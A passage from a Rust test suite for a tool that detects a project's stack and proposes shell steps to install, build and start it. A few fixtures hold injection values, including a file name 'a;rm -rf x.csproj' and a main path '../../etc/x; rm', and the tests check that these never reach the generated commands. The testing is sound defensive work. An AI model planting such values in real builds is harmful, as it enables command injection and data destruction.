        let bad = detect(&repo(&[("package.json", r#"{"dependencies":{"express":"4"},"scripts":{"start":"node a.js"}}"#), ("Procfile", "web: node a.js\u{1b}[0m")], &[]));
        assert_eq!(bad.steps.start, "exec npm start");
        assert!(bad.notes.iter().any(|n| n.contains("Procfile")));
        let good = detect(&repo(&[("package.json", r#"{"dependencies":{"express":"4"}}"#), ("Procfile", "web: node a.js --port $PORT")], &[]));
        assert_eq!(good.steps.start, "exec node a.js --port \"$PORT\"");
        // a project file name with shell syntax never reaches the command
        let net = detect(&Repo::new(vec!["a;rm -rf x.csproj".into()], HashMap::new()));
        assert!(!net.steps.start.contains("rm -rf"), "{}", net.steps.start);
        // the scripts are plain text without control characters, whatever the repository holds
        for text in [r#"{"dependencies":{"express":"4"},"main":"a\u0000b.js"}"#] {
            let d = detect(&repo(&[("package.json", text)], &[]));
            assert!(all_steps(&d).iter().all(|t| !t.chars().any(|c| c.is_control() && c != '\n')));
        }
    }

    #[test]
    fn versions_are_read_from_loose_text() {
        for (t, v) in [(">=18", "18"), ("^20.1.0", "20.1.0"), ("v20", "20"), ("nodejs 20.11.0", "20.11.0"), ("python-3.11.4", "3.11.4"), ("lts/*", ""), ("", ""), ("3.", "3")] {
            assert_eq!(version_in(t), v, "{t}");
        }
    }

    #[test]
    fn next_runs_as_a_process() {
        let d = detect(&repo(&[("package.json", r#"{"dependencies":{"next":"14","react":"18"},"scripts":{"build":"next build","start":"next start"},"engines":{"node":">=20"}}"#), ("package-lock.json", "")], &["app/"]));
        assert_eq!((d.language.as_str(), d.framework.as_str(), d.serve.as_str()), ("node", "Next.js", "process"));
        assert_eq!((d.runtime.as_str(), d.version.as_str(), d.port), ("node", "20", Some(3000)));
        assert_eq!((d.steps.install.as_str(), d.steps.build.as_str(), d.steps.start.as_str()), ("npm ci", "npm run build", "exec npm start"));
    }

    #[test]
    fn next_static_export_is_a_static_site() {
        let d = detect(&repo(&[("package.json", r#"{"dependencies":{"next":"14"},"scripts":{"build":"next build"}}"#), ("next.config.js", "module.exports = { output: 'export' }")], &[]));
        assert_eq!((d.serve.as_str(), d.publish_dir.as_str()), ("static", "out"));
    }

    #[test]
    fn vite_is_static_and_the_package_manager_follows_the_lock_file() {
        let d = detect(&repo(&[("package.json", r#"{"devDependencies":{"vite":"5","react":"18"},"scripts":{"build":"vite build"}}"#), ("pnpm-lock.yaml", "")], &[]));
        assert_eq!((d.framework.as_str(), d.serve.as_str(), d.publish_dir.as_str()), ("Vite + React", "static", "dist"));
        assert_eq!((d.steps.install.as_str(), d.steps.build.as_str()), ("pnpm install --frozen-lockfile", "pnpm run build"));
        let y = detect(&repo(&[("package.json", r#"{"devDependencies":{"vite":"5"},"scripts":{"build":"vite build"}}"#), ("yarn.lock", "")], &[]));
        assert_eq!(y.steps.build, "yarn build");
    }

    #[test]
    fn express_uses_its_start_script_or_main_file() {
        let a = detect(&repo(&[("package.json", r#"{"dependencies":{"express":"4"},"scripts":{"start":"node app.js"}}"#)], &[]));
        assert_eq!((a.framework.as_str(), a.steps.start.as_str()), ("Express", "exec npm start"));
        let b = detect(&repo(&[("package.json", r#"{"dependencies":{"express":"4","pg":"8"},"main":"src/server.js"}"#)], &[]));
        assert_eq!(b.steps.start, "exec node src/server.js");
        assert_eq!(b.services, vec!["postgres"]);
        let evil = detect(&repo(&[("package.json", r#"{"dependencies":{"express":"4"},"main":"../../etc/x; rm"}"#)], &["server.js"]));
        assert_eq!(evil.steps.start, "exec node server.js", "an unsafe main file is ignored");
    }

    #[test]
    fn prisma_adds_a_release_step_and_a_service() {
        let d = detect(&repo(&[("package.json", r#"{"dependencies":{"next":"14","@prisma/client":"5"},"scripts":{"build":"next build","start":"next start"}}"#), ("prisma/schema.prisma", "datasource db {\n  provider = \"postgresql\"\n}")], &[]));
        assert_eq!(d.steps.release, "npx prisma migrate deploy");
        assert_eq!(d.services, vec!["postgres"]);
    }

    #[test]
    fn laravel_is_served_by_php_fpm() {
        let d = detect(&repo(&[("composer.json", r#"{"require":{"php":"^8.2","laravel/framework":"^11.0"}}"#), (".env.example", "APP_KEY=\nDB_CONNECTION=mysql\nREDIS_HOST=127.0.0.1\n")], &["artisan"]));
        assert_eq!((d.framework.as_str(), d.serve.as_str(), d.publish_dir.as_str(), d.version.as_str()), ("Laravel", "php-fpm", "public", "8.2"));
        assert!(d.steps.install.starts_with("composer install --no-dev"));
        assert!(d.steps.release.contains("artisan migrate --force"));
        assert_eq!(d.services, vec!["mysql", "redis"]);
        assert_eq!(d.env_names, vec!["APP_KEY", "DB_CONNECTION", "REDIS_HOST"]);
    }

    #[test]
    fn wordpress_gets_a_warning_not_a_pipeline() {
        let d = detect(&repo(&[], &["wp-config.php", "wp-content/", "wp-includes/", "index.php"]));
        assert_eq!((d.framework.as_str(), d.serve.as_str()), ("WordPress", "php-fpm"));
        assert!(d.notes.iter().any(|n| n.contains("automatic deploys are off")));
    }

    #[test]
    fn django_reads_its_project_from_manage_py() {
        let d = detect(&repo(&[("requirements.txt", "Django==5.0\npsycopg2-binary\ngunicorn\n"), ("manage.py", "os.environ.setdefault(\"DJANGO_SETTINGS_MODULE\", \"mysite.settings\")\n"), (".python-version", "3.12\n")], &[]));
        assert_eq!((d.framework.as_str(), d.serve.as_str(), d.runtime.as_str(), d.version.as_str(), d.port), ("Django", "process", "python", "3.12", Some(8000)));
        assert!(d.steps.start.contains("gunicorn mysite.wsgi:application --bind 127.0.0.1:\"$PORT\""));
        assert!(!d.steps.install.contains("pip install gunicorn"), "gunicorn is already required");
        assert!(d.steps.release.contains("manage.py migrate"));
    }

    #[test]
    fn fastapi_and_flask() {
        let f = detect(&repo(&[("requirements.txt", "fastapi\nuvicorn\n")], &["main.py"]));
        assert_eq!(f.steps.start, "exec .venv/bin/uvicorn main:app --host 127.0.0.1 --port \"$PORT\"");
        let g = detect(&repo(&[("requirements.txt", "flask\n")], &["app.py"]));
        assert!(g.steps.install.ends_with("pip install gunicorn") && g.steps.start.contains("app:app"));
    }

    #[test]
    fn rails_needs_its_key() {
        let d = detect(&repo(&[("Gemfile", "ruby '3.3.0'\ngem 'rails'\ngem 'pg'\n"), (".ruby-version", "3.3.0")], &["config.ru"]));
        assert_eq!((d.framework.as_str(), d.runtime.as_str(), d.version.as_str()), ("Rails", "ruby", "3.3.0"));
        assert!(d.notes.iter().any(|n| n.contains("RAILS_MASTER_KEY")) && d.services.contains(&"postgres".to_string()));
    }

    #[test]
    fn go_rust_java_dotnet_elixir() {
        let g = detect(&repo(&[("go.mod", "module x\n\ngo 1.22.1\n")], &[]));
        assert_eq!((g.language.as_str(), g.version.as_str(), g.steps.start.as_str()), ("go", "1.22.1", "exec ./app"));
        let r = detect(&repo(&[("Cargo.toml", "[package]\nname = \"my-api\"\nversion = \"0.1.0\"\n")], &[]));
        assert_eq!(r.steps.start, "exec ./target/release/my-api");
        let j = detect(&repo(&[("pom.xml", "<project/>")], &["mvnw"]));
        assert!(j.steps.build.starts_with("./mvnw") && j.steps.start.contains("target/*.jar"));
        let n = detect(&repo(&[], &["Api.csproj"]));
        assert!(n.steps.start.contains("out/Api.dll"));
        let e = detect(&repo(&[("mix.exs", "def project do\n [app: :shop, deps: [{:phoenix, \"~> 1.7\"}]]\nend")], &[]));
        assert_eq!(e.framework, "Phoenix");
        assert!(e.steps.start.contains("rel/shop/bin/shop start"));
    }

    #[test]
    fn compose_wins_and_reads_the_published_port() {
        let d = detect(&repo(&[("compose.yaml", "services:\n  web:\n    ports:\n      - \"127.0.0.1:8081:80\"\n"), ("package.json", r#"{"dependencies":{"express":"4"}}"#)], &[]));
        assert_eq!((d.serve.as_str(), d.port), ("container", Some(8081)));
        assert!(d.steps.start.starts_with("docker compose up -d --build"));
    }

    #[test]
    fn a_dockerfile_alone_runs_a_container_only_when_nothing_else_is_known() {
        let c = detect(&repo(&[("Dockerfile", "FROM scratch\nEXPOSE 9000/tcp\n")], &[]));
        assert_eq!((c.serve.as_str(), c.port), ("container", Some(9000)));
        let n = detect(&repo(&[("Dockerfile", "FROM node\n"), ("package.json", r#"{"dependencies":{"express":"4"},"scripts":{"start":"node a.js"}}"#)], &[]));
        assert_eq!(n.serve, "process");
        assert!(n.has_dockerfile && n.notes.iter().any(|x| x.contains("Dockerfile")));
    }

    #[test]
    fn plain_html_and_generators_are_static() {
        assert_eq!(detect(&repo(&[], &["index.html", "style.css"])).serve, "static");
        let h = detect(&repo(&[], &["hugo.toml", "content/"]));
        assert_eq!((h.framework.as_str(), h.publish_dir.as_str()), ("Hugo", "public"));
        let j = detect(&repo(&[("Gemfile", "gem 'jekyll'\n")], &["_config.yml"]));
        assert_eq!((j.framework.as_str(), j.publish_dir.as_str()), ("Jekyll", "_site"));
    }

    #[test]
    fn a_procfile_sets_the_start_command_for_any_stack() {
        let d = detect(&repo(&[("Procfile", "worker: x\nweb: ./bin/server --port $PORT\n"), ("go.mod", "module x\n")], &[]));
        assert_eq!(d.steps.start, "exec ./bin/server --port \"$PORT\"");
        let s = detect(&repo(&[("Procfile", "web: x\n")], &["index.html"]));
        assert_eq!(s.serve, "static", "a static site stays static");
    }

    #[test]
    fn an_unknown_project_asks() {
        let d = detect(&repo(&[("README.md", "hi")], &[]));
        assert_eq!((d.language.as_str(), d.confidence.as_str()), ("unknown", "low"));
        assert!(!d.notes.is_empty());
    }

    /// Every script we propose must at least be valid shell.
    #[test]
    fn proposed_scripts_parse_as_shell() {
        let Ok(probe) = std::process::Command::new("sh").arg("-c").arg("true").output() else { return };
        if !probe.status.success() {
            return;
        }
        let fixtures = vec![
            repo(&[("package.json", r#"{"dependencies":{"next":"14","@prisma/client":"5"},"scripts":{"build":"next build","start":"next start"}}"#), ("prisma/schema.prisma", "provider = \"mysql\"")], &[]),
            repo(&[("composer.json", r#"{"require":{"laravel/framework":"11"}}"#), ("package.json", r#"{"scripts":{"build":"vite build"}}"#)], &[]),
            repo(&[("requirements.txt", "django\n"), ("manage.py", "x")], &[]),
            repo(&[("requirements.txt", "fastapi\n")], &["main.py"]),
            repo(&[("Gemfile", "gem 'rails'\n")], &[]),
            repo(&[("go.mod", "module x\n")], &[]),
            repo(&[("Cargo.toml", "[package]\nname = \"x\"\n")], &[]),
            repo(&[("pom.xml", "x")], &[]),
            repo(&[("build.gradle", "x")], &["gradlew"]),
            repo(&[], &["A.csproj"]),
            repo(&[("mix.exs", "app: :x, :phoenix")], &[]),
            repo(&[("Dockerfile", "EXPOSE 80")], &[]),
            repo(&[("compose.yaml", "x")], &[]),
            repo(&[("Procfile", "web: bundle exec puma -p $PORT")], &["config.ru"]),
            repo(&[("Gemfile", "gem 'jekyll'")], &["_config.yml"]),
            repo(&[], &["mkdocs.yml"]),
        ];
        for (i, f) in fixtures.iter().enumerate() {
            let d = detect(f);
            for (j, text) in all_steps(&d).into_iter().enumerate() {
                if text.is_empty() {
                    continue;
                }
                let mut child = std::process::Command::new("sh").arg("-n").stdin(std::process::Stdio::piped()).stderr(std::process::Stdio::piped()).spawn().unwrap();
                std::io::Write::write_all(child.stdin.as_mut().unwrap(), text.as_bytes()).unwrap();
                let out = child.wait_with_output().unwrap();
                assert!(out.status.success(), "fixture {i} step {j} does not parse: {}\n{text}", String::from_utf8_lossy(&out.stderr));
            }
        }
    }
}
